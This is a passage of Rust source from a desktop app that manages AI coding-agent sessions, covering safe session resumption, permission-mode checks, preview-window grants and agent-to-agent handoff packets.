}

/// Whether a resumed session runs in the mode its Thread was launched in, asking for it again
/// where the runtime started in another. A runtime may load a session in its own default mode,
/// or fall back to a transport that has none (Codex's `exec`), and the resume must not stand
/// in a weaker one.
async fn resumed_as_launched(
    thread: &tervin_core::thread::Thread,
    session: &dyn agent_runtime::AgentSession,
) -> std::result::Result<(), String> {
    let launch = thread.launch.as_ref();
    let want = launch.and_then(|l| l.permission_mode.clone());
    let now = session.session_metadata().permission_mode;
    if thread.agent.runtime_id == "codex"
        && now.as_deref() == Some("codex sandbox")
        && want.as_deref() != Some(agent_runtime::codex::runtime::EXEC_MODE)
    {
        return Err(
            "Codex resumed this Thread on `codex exec`, which asks Tervin nothing and is not \
             what it ran on, so it was stopped again."
                .into(),
        );
    }
    // A Codex Thread held read-only by its Role ran read-only whatever its record asked for,
    // and the adapter refuses anything wider, so the hold is the mode it is resumed in.
    let held_read_only = thread.agent.runtime_id == "codex"
        && thread.role.as_ref().is_some_and(|role| {
            role.permission != tervin_core::PermissionLevel::AsRules
                || role.tools.as_ref().is_some_and(|tools| {
                    !tools.contains(&tervin_core::ToolKind::Edit)
                        && !tools.contains(&tervin_core::ToolKind::Shell)
                })
        });
    let Some(want) = want.filter(|_| !held_read_only) else {
        return Ok(());
    };
    if now.as_deref() == Some(want.as_str()) {
        return Ok(());
    }
    session.set_permission_mode(&want).await.map_err(|e| {
        format!(
            "{} resumed this Thread in another mode and refused `{want}`, the one it ran in \
             ({e}), so it was stopped again.",
            thread.agent.display_name
        )
    })
}

struct PreparedResume {
    thread: tervin_core::thread::Thread,
    resolved: ResolvedLaunch,
    placement: ThreadPlacement,
    config: LaunchConfig,
    resume_id: String,
    hold: Option<(
        tervin_core::PermissionLevel,
        tervin_core::TaskId,
        Option<crate::state::RoleHold>,
    )>,
}

/// Every check a resume makes before anything starts, each refusal a sentence a person can
/// act on. **Blocking**: the store, the board and git.
fn prepare_resume(state: &AppState, id: &ThreadId) -> Result<PreparedResume> {
    let refuse = |code: &str, why: String| CommandError::new(code, why);
    let thread = state.store.get_thread(id)?.ok_or_else(|| {
        refuse(
            "no_such_thread",
            "That Thread is not in this workspace's record.".into(),
        )
    })?;
    let runtime_name = thread.agent.display_name.clone();
    let Some(launch) = thread.launch.clone() else {
        return Err(refuse(
            "resume_unrecorded",
            "Tervin has no record of how this Thread was launched, so it cannot resume it. \
             It was started before Tervin kept one, seen in a pane, run in a container, or \
             stopped."
                .into(),
        ));
    };
    let Some(resume_id) = thread
        .resume_id
        .clone()
        .filter(|r| is_session_token(&thread.agent.runtime_id, r))
    else {
        return Err(refuse(
            "resume_no_session",
            format!("{runtime_name} reported no session id for this Thread, so there is nothing to resume."),
        ));
    };
    if launch.tier != tervin_core::Isolation::Worktree {
        return Err(refuse(
            "resume_container",
            "This Thread ran in a container, and Tervin does not resume one on the host.".into(),
        ));
    }

    // The profile it ran under, by id and never the default, read once and used for both the
    // checks and the launch (055 review I4).
    let gone = || {
        refuse(
            "resume_profile_gone",
            format!(
                "Profile `{}`, which this Thread ran under, is no longer configured, so it is \
                 not resumed under another.",
                launch.profile_id
            ),
        )
    };
    if state.profile(Some(&launch.profile_id)).is_none() {
        return Err(gone());
    }
    let resolved = resolve_launch(
        state,
        Some(&launch.profile_id),
        launch.model.as_deref(),
        launch.effort.as_deref(),
    )
    .map_err(|e| if e.code == "no_profile" { gone() } else { e })?;
    let profile = resolved.profile.clone();
    if profile.runtime_id != thread.agent.runtime_id
        || execution_identity(&profile) != launch.identity
    {
        return Err(refuse(
            "resume_profile_changed",
            format!(
                "Profile `{}` has changed since this Thread ran under it (its program, \
                 arguments, environment or secrets), so it is not resumed as someone else.",
                profile.name
            ),
        ));
    }
    if let tervin_core::CapabilityLevel::Unsupported { reason } =
        resolved.runtime.capabilities().resume
    {
        return Err(refuse(
            "resume_unsupported",
            format!("{runtime_name} cannot resume a session: {reason}"),
        ));
    }

    let placement = resume_placement(&state.git, &thread, &launch)?;

    // A Task's Thread only while its Task still names it (055 review I6): a Send back or an
    // archive that let it go is not undone by a resume.
    let hold = match &launch.task_id {
        None => None,
        Some(task_id) => {
            let task = state
                .work
                .task(task_id)
                .map_err(|e| CommandError::new("board_unreadable", e))?
                .filter(|task| {
                    task.archived_at.is_none()
                        && task.thread_id.as_ref() == Some(id)
                        && !matches!(
                            task.status,
                            tervin_work::TaskStatus::Done | tervin_work::TaskStatus::Cancelled
                        )
                })
                .ok_or_else(|| {
                    refuse(
                        "resume_task_moved",
                        "This Thread's Task is finished, archived or no longer assigned to it, \
                         so it is not resumed."
                            .into(),
                    )
                })?;
            let level = thread
                .role
                .as_ref()
                .map(|r| r.permission)
                .unwrap_or_default();
            let limited = state
                .work
                .token_use(&task.id)
                .map_err(|e| CommandError::new("board_unreadable", e))?
                .is_some_and(|tokens| tokens.limit.is_some());
            // Codex reports the conversation's whole total, which after a resume includes what
            // was already counted against the Task, and nothing tells the two apart.
            if limited && thread.agent.runtime_id == "codex" {
                return Err(refuse(
                    "resume_token_limit",
                    "Codex reports the whole conversation's tokens, so after a resume Tervin \
                     could not tell what was already counted against this Task's token limit \
                     from what is new. Take the limit off the Task to resume it."
                        .into(),
                ));
            }
            // The tools the launch fixed, held again; a Thread stored before Tervin kept them
            // is not checked (spec 012).
            let role = thread.role.as_ref().and_then(|r| {
                Some(crate::state::RoleHold {
                    id: r.id.as_str().to_string(),
                    name: r.name.clone(),
                    tools: r.tools.clone()?,
                })
            });
            Some((level, task.id, role))
        }
    };

    let mut config = LaunchConfig::new(id.clone(), placement.cwd().display().to_string());
    config.project = launch.project.clone();
    config.model = launch.model.clone();
    config.effort = launch.effort.clone();
    config.permission_mode = launch.permission_mode.clone();
    config.task_title = Some(thread.task_title.clone());
    config.env = profile.resolved_env();
    // A new token: a session the earlier launch held ends, and what was held in it with it.
    state.previews.end_thread(
        id.as_str(),
        "Tervin, when the Thread was launched again with a new token",
    );
    config.env.extend(crate::drive::thread_env(id.as_str()));
    config.binary = Some(profile.binary.clone()).filter(|b| !b.trim().is_empty());
    config.extra_args = profile.args.clone();
    if let Some((level, task, role)) = &hold {
        config.permission_level = *level;
        // Codex's sandbox is chosen from these, so a resume is held as the launch was.
        config.role_tools = role.as_ref().map(|role| role.tools.clone());
        config.token_limited = state
            .work
            .token_use(task)
            .map_err(|e| CommandError::new("board_unreadable", e))?
            .is_some_and(|tokens| tokens.limit.is_some());
    }
    let config = config.with_port(launch.port);
    Ok(PreparedResume {
        thread,
        resolved,
        placement,
        config,
        resume_id,
        hold,
    })
}

/// Where a resumed Thread runs: the checkout it was launched in, if git still lists it on its
/// branch in its repository and its directory is still inside it (055 review I5), or the
/// directory it shared.
fn resume_placement(
    git: &git_service::GitService,
    thread: &tervin_core::thread::Thread,
    launch: &tervin_core::thread::LaunchRecord,
) -> Result<ThreadPlacement> {
    let refuse = |why: String| CommandError::new("resume_placement", why);
    let cwd = PathBuf::from(&thread.cwd);
    let Some(path) = thread.worktree.as_deref().map(PathBuf::from) else {
        if !cwd.is_dir() {
            return Err(refuse(format!(
                "{} is no longer a directory, so this Thread is not resumed.",
                cwd.display()
            )));
        }
        // A different checkout moved into the same path does not hold the commit it ran on.
        if let Some(commit) = &launch.commit {
            if !git.has_commit(&cwd, commit) {
                return Err(refuse(format!(
                    "{} no longer holds commit {commit}, which this Thread ran on, so it is \
                     another checkout and the Thread is not resumed there.",
                    cwd.display()
                )));
            }
        }
        return Ok(ThreadPlacement::Shared {
            reason: "This Thread was launched in the project's own working tree, and is resumed \
                     there, so its edits land in the files you are looking at."
                .to_string(),
            path: cwd,
        });
    };
    let (Some(repo), Some(branch)) = (launch.repo.as_deref(), thread.git_branch.as_deref()) else {
        return Err(refuse(
            "Tervin did not record which repository this Thread's worktree came from, so it \
             is not resumed."
                .into(),
        ));
    };
    let repo = PathBuf::from(repo);
    let gone = || {
        refuse(format!(
            "This Thread's worktree {} is no longer a checkout of {} on {branch}, so it is \
             not resumed.",
            path.display(),
            repo.display()
        ))
    };
    let canonical = path.canonicalize().map_err(|_| gone())?;
    // Asked from inside the worktree, by git's own answer: a different checkout put at the same
    // path, on a branch of the same name, is not a checkout of the recorded repository.
    if !git.is_checkout_of(&path, &repo) {
        return Err(gone());
    }
    let on_branch = git
        .worktrees(&path)
        .map_err(|e| {
            refuse(format!(
                "git could not describe {} ({e}), so this Thread is not resumed.",
                path.display()
            ))
        })?
        .into_iter()
        .any(|w| {
            w.is_current
                && w.branch.as_deref() == Some(branch)
                && Path::new(&w.path).canonicalize().ok().as_ref() == Some(&canonical)
        });
    if !on_branch {
        return Err(gone());
    }
    // Asked of the resolved path, so a directory since replaced by a link out of the checkout
    // is not followed.
    if relative_within(&cwd, &canonical).is_none() {
        return Err(refuse(format!(
            "{} no longer leads inside this Thread's worktree {}, so it is not resumed.",
            cwd.display(),
            path.display()
        )));
    }
    Ok(ThreadPlacement::Isolated {
        worktree: ThreadWorktree {
            path,
            cwd,
            repo,
            branch: branch.to_string(),
        },
        tier: launch.tier,
    })
}

/// Keep the session id a `thread.started` reports on the Thread's row, which is what a resume
/// after a restart hands the runtime back, as an argument: so only a short token is kept.
/// Answers whether one was kept.
pub fn keep_session_id(
    store: &block_engine::Store,
    thread_id: &ThreadId,
    event: &tervin_core::TervinEvent,
) -> std::result::Result<bool, block_engine::StoreError> {
    match &event.payload {
        tervin_core::EventPayload::ThreadStarted {
            resume_id: Some(resume_id),
            ..
        } if is_session_token(&event.agent.runtime_id, resume_id) => {
            store.set_thread_resume_id(thread_id, resume_id)?;
            Ok(true)
        }
        _ => Ok(false),
    }
}

/// Whether a session id is one a resume may hand back to `runtime_id`.
///
/// Claude Code and Codex take it on their command line, where each also reads a name, or a flag
/// where it begins with `-`: so only the UUID they issue is kept, which is neither. Every other
/// runtime takes it back inside a JSON field, as ACP's `sessionId`, where any short id without
/// control characters is only an id.
pub fn is_session_token(runtime_id: &str, id: &str) -> bool {
    if matches!(runtime_id, "claude-code" | "codex") {
        return uuid::Uuid::try_parse(id)
            .is_ok_and(|u| u.hyphenated().to_string() == id.to_ascii_lowercase());
    }
    (1..=1024).contains(&id.len()) && !id.chars().any(char::is_control)
}

/// The record a launched Thread is persisted as before its first event: `starting`, under
/// the Role a board launch names, or none (spec 005, FR-001).
pub fn launched_thread(
    identity: tervin_core::AgentIdentity,
    id: ThreadId,
    cwd: String,
    title: String,
    role: Option<tervin_core::ThreadRole>,
) -> tervin_core::thread::Thread {
    let mut thread = tervin_core::thread::Thread::new(identity, cwd, title);
    thread.id = id;
    thread.state = tervin_core::ThreadState::Starting;
    thread.role = role;
    thread
}

/// Continue a Thread, and say what happened to what was attached.
///
/// The rebase is [`thread_start`]'s, for the reason [`rebase_attachments`] gives: an
/// agent rooted in a worktree is confined to it, so `@src/lib.rs` resolved against the
/// project tree is a path the agent is either refused or — worse, because it looks like
/// it worked — allowed to read a stale copy of. Doing it only on the first prompt meant
/// every reply after it attached a file from a tree the agent is not in, silently.
///
/// The notices are returned rather than pushed, so the surface that knows a prompt was
/// just sent is the one that says a file went with it unchanged.
#[tauri::command]
pub async fn thread_send(
    state: State<'_, Arc<AppState>>,
    thread_id: String,
    content: String,
    attachments: Vec<Attachment>,
) -> Result<Vec<String>> {
    let session = session_for(&state, &thread_id)?;
    let id = ThreadId::from_external(thread_id);
    let worktree = state.thread_worktree(&id);
    let (attachments, mut notices) = rebase_attachments(attachments, worktree.as_ref());
    // Held until the prompt is with the agent, so no restore runs between the two.
    let (_gate, said) = crate::checkpoints::before_prompt_in_data(
        state.git.clone(),
        worktree.as_ref().map(|w| w.path.clone()),
        id.as_str().to_string(),
        content.clone(),
    )
    .await;
    notices.extend(said);
    agent_runtime::runtime::dispatch_prompt(&*session, content, attachments)
        .await
        .map_err(|e| CommandError::new("send", e))?;
    crate::gates::thread_sent(&state, &id);
    Ok(notices)
}

#[tauri::command]
pub async fn thread_interrupt(state: State<'_, Arc<AppState>>, thread_id: String) -> Result<()> {
    let session = session_for(&state, &thread_id)?;
    session
        .interrupt()
        .await
        .map_err(|e| CommandError::new("interrupt", e))
}

#[tauri::command]
pub async fn thread_set_permission_mode(
    state: State<'_, Arc<AppState>>,
    thread_id: String,
    mode: String,
) -> Result<()> {
    let session = session_for(&state, &thread_id)?;
    session
        .set_permission_mode(&mode)
        .await
        .map_err(|e| CommandError::new("permission_mode", e))?;
    // Only once the adapter accepted it: a resume starts the agent in the mode it was in. The
    // session's mode as it is at the write, one write at a time, so two changes in flight cannot
    // leave the earlier one on disk; and where it cannot be written, no resume is offered at all
    // rather than one in a mode the agent has since left.
    static MODE_WRITES: parking_lot::Mutex<()> = parking_lot::Mutex::new(());
    let store = state.store.clone();
    let id = ThreadId::from_external(thread_id);
    blocking(move || {
        let _one = MODE_WRITES.lock();
        let now = session.session_metadata().permission_mode.unwrap_or(mode);
        if let Err(e) = store.set_thread_launch_mode(&id, &now) {
            let _ = store.set_thread_launch(&id, None);
            return Err(e.into());
        }
        Ok(())
    })
    .await
}

/// Answer a question the Thread's runtime asked, from the person's press (spec 003 FR-010).
///
/// `answers` are the labels they chose. Reached only from a press: nothing in the host
/// answers a question on anyone's behalf, and a runtime that asks none refuses.
#[tauri::command]
pub async fn thread_answer_question(
    state: State<'_, Arc<AppState>>,
    thread_id: String,
    question_id: String,
    answers: Vec<String>,
) -> Result<()> {
    let session = session_for(&state, &thread_id)?;
    session
        .answer_question(&question_id, answers)
        .await
        .map_err(|e| CommandError::new("answer_question", e))
}

/// The person started interacting with a question's card (review round 2's correction to
/// spec 003: never sent on display). The runtime decides what that disarms; Muse stops a
/// timed question's countdown, once, and not after it settled.
#[tauri::command]
pub async fn thread_question_engaged(
    state: State<'_, Arc<AppState>>,
    thread_id: String,
    question_id: String,
) -> Result<()> {
    let session = session_for(&state, &thread_id)?;
    session
        .question_engaged(&question_id)
        .await
        .map_err(|e| CommandError::new("question_engaged", e))
}

/// Take a handle to a live session, releasing the registry lock immediately.
fn session_for(state: &AppState, thread_id: &str) -> Result<Arc<dyn agent_runtime::AgentSession>> {
    let id = ThreadId::from_external(thread_id.to_string());
    state
        .threads
        .read()
        .get(&id)
        .map(|t| t.session.clone())
        .ok_or_else(|| CommandError::new("no_thread", "That Thread is not running."))
}

/// Spec 034 FR-006, `browser_open` there: the person opens a preview from the palette, as
/// this app's child with a channel to it (044 T008). Nothing an agent can call reaches this.
/// Answers once the window is up, or with why it could not be.
#[tauri::command]
pub async fn preview_open(
    state: State<'_, Arc<AppState>>,
    address: String,
) -> Result<crate::drive::PreviewRow> {
    let state = Arc::clone(&state);
    blocking(move || {
        state
            .previews
            .open(&address)
            .map_err(|e| CommandError::new("preview", e))
    })
    .await
}

/// The previews this app opened, and who is driving each.
#[tauri::command]
pub fn drive_list(state: State<'_, Arc<AppState>>) -> Vec<crate::drive::PreviewRow> {
    state.previews.list()
}

/// Whether a Thread is one this Tervin launched and is running now: the one test of who may
/// be granted a session and whose session stands (D8).
fn thread_is_running(state: &AppState, thread_id: &str) -> bool {
    let id = ThreadId::from_external(thread_id.to_string());
    state
        .threads
        .read()
        .get(&id)
        .is_some_and(|thread| thread.session.is_running())
}

/// End the sessions whose Thread has stopped or that have sat idle (D9). Called on a timer
/// the app starts, so it does not wait for the window to look.
pub fn drive_sweep(state: &AppState) {
    state.previews.sweep(
        |thread| thread_is_running(state, thread),
        crate::drive::IDLE_END,
    );
}

/// The person lets one running Thread drive a new window on a preview's address (044 FR-003,
/// security design D4 and D8). The only route to a session: no `ctl` verb, MCP tool or other
/// command makes one, and `preview_drive.rs` holds that by reading the source. `drive.rs`
/// records it before it takes effect, and refuses it if it cannot (D10).
/// Why an approved preview action was not done: its approval could not be written down.
pub const BROWSE_NOT_RECORDED: &str =
    "Tervin could not write your approval to the audit log, so the preview was not told.";

#[tauri::command]
pub async fn drive_grant(
    state: State<'_, Arc<AppState>>,
    preview_id: u64,
    thread_id: String,
) -> Result<crate::drive::PreviewRow> {
    let state = Arc::clone(&state);
    blocking(move || {
        let running = thread_is_running(&state, &thread_id);
        // A Thread this Tervin launched and is running: its name is Tervin's to give.
        let name = state
            .threads
            .read()
            .get(&ThreadId::from_external(thread_id.clone()))
            .filter(|_| running)
            .map(|thread| {
                let short: String = thread_id.chars().take(8).collect();
                format!("{} · Thread {short}", thread.identity.display_name)
            })
            .ok_or_else(|| CommandError::new("no_thread", "That Thread is not running."))?;
        state
            .previews
            .grant_session(preview_id, &thread_id, &name)
            .map_err(|e| CommandError::new("drive", e))
    })
    .await
}

/// The person's Stop in the main window: the session ends and the preview closes (D9).
/// `drive.rs` records the end, and never holds Stop back for want of the row.
#[tauri::command]
pub fn drive_stop(state: State<'_, Arc<AppState>>, preview_id: u64) -> Result<()> {
    state
        .previews
        .stop(preview_id, "the person, in the main window")
        .map_err(|e| CommandError::new("drive", e))
}

#[derive(Debug, Serialize)]
pub struct ThreadInfo {
    pub thread_id: String,
    pub profile_id: String,
    pub runtime_id: String,
    pub running: bool,
    /// Whether the next prompt continues this Thread instead of starting one.
    ///
    /// Reported separately from `running` because they disagree on Codex, where a
    /// session is resumable for the whole time no process is alive. The composer keys
    /// on this one; `running` still answers "is there a process to stop".
    pub accepts_input: bool,
    /// Whether a prompt sent right now would be refused because a turn is in flight.
    pub turn_active: bool,
    pub metadata: agent_runtime::SessionMetadata,
    pub permissions: agent_runtime::PermissionState,
    pub capabilities: tervin_core::Capabilities,
    pub diagnostics: Vec<agent_runtime::runtime::RuntimeDiagnostic>,
    /// Where this Thread's edits go, as [`ThreadStartResponse::placement`] said it at launch.
    pub placement: ThreadPlacement,
}

#[tauri::command]
pub fn thread_info(state: State<'_, Arc<AppState>>, thread_id: String) -> Option<ThreadInfo> {
    info_of_running_thread(&state, thread_id)
}

/// The body of [`thread_info`]. `pub` for the test of it, which has no Tauri state.
pub fn info_of_running_thread(state: &AppState, thread_id: String) -> Option<ThreadInfo> {
    let id = ThreadId::from_external(thread_id.clone());
    let threads = state.threads.read();
    threads.get(&id).map(|t| ThreadInfo {
        thread_id,
        profile_id: t.profile_id.clone(),
        runtime_id: t.runtime_id.clone(),
        running: t.session.is_running(),
        accepts_input: t.session.accepts_input(),
        turn_active: t.session.turn_active(),
        metadata: t.session.session_metadata(),
        permissions: t.session.permissions(),
        capabilities: t.session.capabilities(),
        diagnostics: t.session.diagnostics(),
        placement: t.placement.clone(),
    })
}

#[tauri::command]
pub async fn thread_events(
    state: State<'_, Arc<AppState>>,
    thread_id: String,
    limit: usize,
) -> Result<Vec<tervin_core::TervinEvent>> {
    let store = state.store.clone();
    let id = ThreadId::from_external(thread_id);
    blocking(move || {
        store
            .thread_events(&id, limit.min(5000))
            .map_err(CommandError::from)
    })
    .await
}

/// Build a portable handoff from a Thread's recorded work.
///
/// Reads the persisted event stream rather than live state, so a handoff can be taken
/// from a Thread that has already finished — which is when it is usually wanted.
#[tauri::command]
pub async fn thread_handoff(
    state: State<'_, Arc<AppState>>,
    thread_id: String,
    ask_of_next: Option<String>,
    left_out: Option<Vec<String>>,
) -> Result<HandoffResponse> {
    let state = state.inner().clone();
    let id = ThreadId::from_external(thread_id);
    let mut names = runtime_display_names(&state.agents.read());
    // A running Thread by what it was started as: another agent can have its runtime id now (#133).
    if let Some(running) = state.threads.read().get(&id) {
        let started_as = running.identity.display_name.clone();
        names.insert(running.runtime_id.clone(), started_as);
    }
    blocking(move || {
        prepare_handoff_with(
            &state.store,
            &state.handoff_snapshots,
            &id,
            &names,
            ask_of_next.as_deref(),
            &left_out.unwrap_or_default(),
        )
    })
    .await
}

/// How many of a Thread's events a packet is built from.
///
/// The whole stream in any Thread a person works in: a partial one produces a briefing that
/// reads as complete, so a Thread longer than this says so in the packet rather than quietly
/// handing over its oldest part.
const HANDOFF_EVENT_LIMIT: usize = 50_000;

/// Build a packet from a Thread and keep it as a snapshot, the body of `thread_handoff`.
///
/// Everything from the read of the Thread to the insert of its snapshot happens while holding
/// the snapshots, which every deletion of a Thread's record also holds, so a packet is never
/// kept for a Thread that has been forgotten. The Thread must have its row as well as events:
/// another Tervin on this database does not know this one forgot a Thread, and its agent can
/// still append events for it, which prove nothing about the record the person asked to delete.
///
/// `names` is [`runtime_display_names`]: a stored event keeps only its runtime's id, and a
/// packet that called the agent "claude-code" would name it as nothing calls itself.
pub fn prepare_handoff(
    store: &block_engine::Store,
    snapshots: &crate::handoff_snapshots::HandoffSnapshots,
    id: &ThreadId,
    names: &std::collections::HashMap<String, String>,
) -> Result<HandoffResponse> {
    prepare_handoff_with(store, snapshots, id, names, None, &[])
}

/// [`prepare_handoff`] with the person's ask of the next agent, in place of the one Tervin
/// proposes, and lines they typed for `## Left out`.
pub fn prepare_handoff_with(
    store: &block_engine::Store,
    snapshots: &crate::handoff_snapshots::HandoffSnapshots,
    id: &ThreadId,
    names: &std::collections::HashMap<String, String>,
    ask_of_next: Option<&str>,
    left_out: &[String],
) -> Result<HandoffResponse> {
    if ask_of_next.is_some_and(|ask| {
        ask.trim().is_empty() || ask.chars().count() > agent_runtime::handoff::MAX_ASK
    }) {
        return Err(CommandError::new(
            "packet_blank_ask",
            "Write one instruction for the next agent.",
        ));
    }
    let mut held = snapshots.guard();
    let no_record = || {
        CommandError::new(
            "no_events",
            "This Thread has no recorded work to hand over.",
        )
    };
    if !store.thread_exists(id)? {
        return Err(no_record());
    }
    // The page and the count from one hold of the connection: the packet is the record as it
    // stood at that instant, and it names exactly what of that record it does not hold. An
    // event recorded afterwards is after the packet; a Thread still working says so itself.
    let (mut events, rows_read, stored) = store.thread_events_counted(id, HANDOFF_EVENT_LIMIT)?;
    if events.is_empty() {
        return Err(no_record());
    }
    for event in &mut events {
        if let Some(name) = names.get(event.agent.runtime_id.as_str()) {
            event.agent.display_name = name.clone();
        }
    }
    let mut bundle = agent_runtime::ContextBundle::from_events(&events);
    if let Some(ask) = ask_of_next {
        bundle.ask_of_next = ask.trim().to_string();
    }
    // After the steps Tervin found in flight, which Stint's rule names first.
    bundle.left_out.extend(
        left_out
            .iter()
            .map(|line| line.trim())
            .filter(|line| !line.is_empty())
            .map(str::to_string),
    );
    let unreadable = rows_read - events.len();
    let beyond = stored - rows_read;
    for line in [
        (unreadable > 0).then(|| format!("{unreadable} recorded events Tervin could not read")),
        (beyond > 0).then(|| {
            format!(
                "{beyond} recorded events after the first {HANDOFF_EVENT_LIMIT}; this packet was \
                 built from the oldest"
            )
        }),
    ]
    .into_iter()
    .flatten()
    {
        bundle.omissions.push(line.clone());
        bundle.cut.push(line);
    }

    let carried = bundle.carried_len();
    if carried > agent_runtime::handoff::MAX_CARRIED_BRIEFING {
        return Err(CommandError::new(
            "carried_too_long",
            format!(
                "The earlier handoffs carried here are {carried} characters, more than a packet \
                 holds. Nothing was sent; start the next agent from the task, or attach the \
                 earlier packet as a file."
            ),
        ));
    }

    let built_at = tervin_core::now();
    bundle.packet = Some(agent_runtime::handoff::PacketMark {
        from_thread: id.clone(),
        built_at,
    });
    bundle.fit();
    let prompt = bundle.to_prompt();
    let snapshot = crate::handoff_snapshots::Snapshot::new(id.clone(), prompt.clone(), built_at)
        .map_err(|e| {
            CommandError::new(
                "no_random_id",
                format!(
                    "Tervin could not get a random id for this packet from the operating \
                     system ({e}), so it kept nothing. Nothing was sent."
                ),
            )
        })?;
    let snapshot_id = snapshot.id.clone();
    held.insert(snapshot);
    Ok(HandoffResponse {
        summary: bundle.describe(),
        snapshot_id,
        cut: bundle.cut.clone(),
        tokens_estimate: bundle.tokens_estimate,
        over_ceiling_by: bundle.over_ceiling_by,
        prompt,
        bundle,
    })
}

#[derive(Debug, Serialize)]
pub struct HandoffResponse {
    /// Ready to send as the first prompt of a new Thread.
    pub prompt: String,
    /// One line for the UI.
    pub summary: String,
    pub bundle: agent_runtime::ContextBundle,
    /// The id the send names this packet by. Single use, and gone when its Thread is.
    pub snapshot_id: String,
    /// What of this Thread's recorded events the packet left out, in the words `## Not included`
    /// uses; that section also states what no packet ever holds, which is not listed here.
    pub cut: Vec<String>,
    /// `ceil(characters / 4)` of `prompt`.
    pub tokens_estimate: usize,
    /// Set when the parts that are never cut are over the ceiling on their own.
    pub over_ceiling_by: Option<usize>,
}

/// Who receives a handoff: a Thread started for it, or one already running.
#[derive(Debug, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum HandoffTarget {
    Launch {
        profile_id: Option<String>,
        cwd: Option<String>,
        model: Option<String>,
        effort: Option<String>,
        permission_mode: Option<String>,
        #[serde(default)]
        share_worktree: bool,
    },
    Thread {
        thread_id: String,
    },
}

/// A handoff that left.
#[derive(Debug, Serialize)]
pub struct HandoffSent {
    pub thread_id: String,
    pub prompt_event_id: String,
    /// True when the bytes were handed to the runtime's transport. False for a prompt the
    /// runtime only queued (the local adapter), which Tervin cannot confirm arrived; no
    /// receipt is written for it.
    pub handed_over: bool,
    /// The host's own comparison of the bytes sent with the packet it prepared.
    pub edited: bool,
    pub tokens_estimate: usize,
    /// Set when the bytes were handed over but Tervin could not save the receipt saying so:
    /// the delivery happened, and the record of it did not.
    pub receipt_problem: Option<String>,
}

/// What [`deliver_handoff`] did, for the command to answer with and emit.
pub struct HandoffDelivered {
    pub sent: HandoffSent,
    /// Written to the store already; the command also emits it to the window.
    pub receipt: Option<tervin_core::TervinEvent>,
}

/// Send a prepared packet, exactly as shown and edited, as a new or running Thread's prompt.
///
/// No attachments, no `@path` expansion, no trimming: `text` goes to `send_input` as it came,
/// which is why this does not go through `thread_send`. The packet is named by the id Tervin
/// issued and nothing else; whether it was edited is measured here. A receipt is written only
/// when the bytes were handed over, and the packet goes back only when nothing was sent and its
/// Thread was not forgotten meanwhile.
#[tauri::command]
pub async fn thread_handoff_send(
    state: State<'_, Arc<AppState>>,
    app: AppHandle,
    snapshot_id: String,
    text: String,
    target: HandoffTarget,
) -> Result<HandoffSent> {
    let state = state.inner();
    send_handoff(
        state,
        snapshot_id,
        text,
        target,
        // Announced whatever the send does next: a Thread started for a packet that then
        // fails to go must still be visible, to be used or stopped.
        |resolved, request| async {
            launch_thread(state, &app, resolved, request, None, true)
                .await
                .map(|started| started.thread_id)
        },
        |receipt| {
            let _ = app.emit("thread://event", receipt);
        },
    )
    .await
}

/// The body of [`thread_handoff_send`], with the two things that need a window passed in: how
/// a Thread is launched and registered, and how a receipt reaches the timeline. Tests drive it
/// with an `AppState` of their own and a launcher that starts a real agent.
pub async fn send_handoff<L, F>(
    state: &Arc<AppState>,
    snapshot_id: String,
    text: String,
    target: HandoffTarget,
    launch: L,
    emit: impl Fn(&tervin_core::TervinEvent),
) -> Result<HandoffSent>
where
    L: FnOnce(ResolvedLaunch, ThreadStartRequest) -> F,
    // The launched Thread's id, once it is registered in `state.threads`.
    F: std::future::Future<Output = Result<String>>,
{
    // Refusals that touch nothing come first; the packet is not taken for them.
    enum Ready {
        Launch(ResolvedLaunch, Box<ThreadStartRequest>),
        Running(
            ThreadId,
            Arc<dyn agent_runtime::AgentSession>,
            tervin_core::AgentIdentity,
        ),
    }
    let ready = match target {
        HandoffTarget::Launch {
            profile_id,
            cwd,
            model,
            effort,
            permission_mode,
            share_worktree,
        } => {
            let resolved = resolve_launch(
                state,
                profile_id.as_deref(),
                model.as_deref(),
                effort.as_deref(),
            )?;
            Ready::Launch(
                resolved,
                Box::new(ThreadStartRequest {
                    profile_id,
                    cwd,
                    prompt: String::new(),
                    attachments: Vec::new(),
                    model,
                    effort,
                    permission_mode,
                    task_title: None,
                    resume_id: None,
                    share_worktree,
                    trigger_match: None,
                }),
            )
        }
        HandoffTarget::Thread { thread_id } => {
            let id = ThreadId::from_external(thread_id);
            let (session, identity) = state
                .threads
                .read()
                .get(&id)
                .map(|t| (t.session.clone(), t.identity.clone()))
                .ok_or_else(|| CommandError::new("no_thread", "That Thread is not running."))?;
            if !session.accepts_input() || session.turn_active() {
                return Err(CommandError::new(
                    "handoff_busy",
                    "That Thread is busy or has ended; nothing was sent.",
                ));
            }
            Ready::Running(id, session, identity)
        }
    };

    let Some(taken) = state.handoff_snapshots.take(&snapshot_id) else {
        return Err(CommandError::new(
            "handoff_expired",
            "This packet is no longer prepared: it was sent, replaced by newer ones, or its \
             Thread was forgotten. Nothing was sent; prepare it again.",
        ));
    };

    let (to_thread, session, identity, launched) = match ready {
        Ready::Launch(resolved, mut request) => {
            let identity = resolved.runtime.identity();
            let source = state
                .store
                .get_thread(&taken.snapshot().from_thread)
                .ok()
                .flatten()
                .map(|t| t.task_title)
                .filter(|t| !t.trim().is_empty())
                .unwrap_or_else(|| "an earlier Thread".to_string());
            request.task_title = Some(format!("Handoff from {source}"));
            let started = match launch(resolved, *request).await {
                Ok(started) => started,
                Err(e) => {
                    let kept = taken.put_back();
                    return Err(not_sent(&e.message, kept));
                }
            };
            let session = match session_for(state, &started) {
                Ok(session) => session,
                Err(_) => {
                    let kept = taken.put_back();
                    return Err(not_sent(
                        "the new Thread was stopped before the packet was sent to it",
                        kept,
                    ));
                }
            };
            (ThreadId::from_external(started), session, identity, true)
        }
        Ready::Running(id, session, identity) => (id, session, identity, false),
    };

    // A packet is a prompt like any other: checkpointed first, and held until it is sent.
    let (_gate, said) = crate::checkpoints::before_prompt_in_data(
        state.git.clone(),
        state.thread_worktree(&to_thread).map(|w| w.path),
        to_thread.as_str().to_string(),
        text.clone(),
    )
    .await;
    if let Some(said) = said {
        tracing::warn!("{said}");
    }
    // Before the send, not after: a Task's old check results are not about the new work
    // (#702), and a send that fails or may have gone must not leave them standing, nor may a
    // clear that lands late erase the new turn's checks.
    crate::gates::thread_sent(state, &to_thread);
    let delivered = deliver_handoff(&state.store, taken, &session, &to_thread, identity, text)
        .await
        .map_err(|mut e| {
            // Said only where it is known: after "nothing was sent", the new Thread holds no
